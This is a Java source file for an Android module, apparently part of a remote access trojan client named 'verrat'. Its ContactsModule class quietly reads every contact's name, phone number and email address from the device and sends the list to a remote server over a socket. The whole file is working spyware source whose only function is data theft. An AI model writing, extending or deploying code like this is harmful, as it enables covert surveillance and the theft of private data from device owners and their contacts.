package com.verrat.client.modules;

import android.content.Context;
import android.database.Cursor;
import android.provider.ContactsContract;
import android.util.Log;
import com.verrat.client.utils.SocketClient;
import org.json.JSONArray;
import org.json.JSONObject;

public class ContactsModule {
    private static final String TAG = "ContactsModule";
    private final Context ctx;

    public ContactsModule(Context ctx) { this.ctx = ctx; }

    public void collectAndSend(SocketClient socket) {
        try {
            JSONArray result = new JSONArray();
            Cursor c = ctx.getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER,
                    ContactsContract.CommonDataKinds.Email.ADDRESS
                }, null, null, null);
            if (c != null) {
                while (c.moveToNext()) {
                    JSONObject contact = new JSONObject();
                    contact.put("name",  c.getString(0));
                    contact.put("phone", c.getString(1));
                    contact.put("email", c.getString(2) != null ? c.getString(2) : "");
                    result.put(contact);
                }
                c.close();
            }
            socket.emitData("contacts", result);
        } catch (Exception e) {
            Log.e(TAG, "collectAndSend: " + e.getMessage());
        }
    }
}
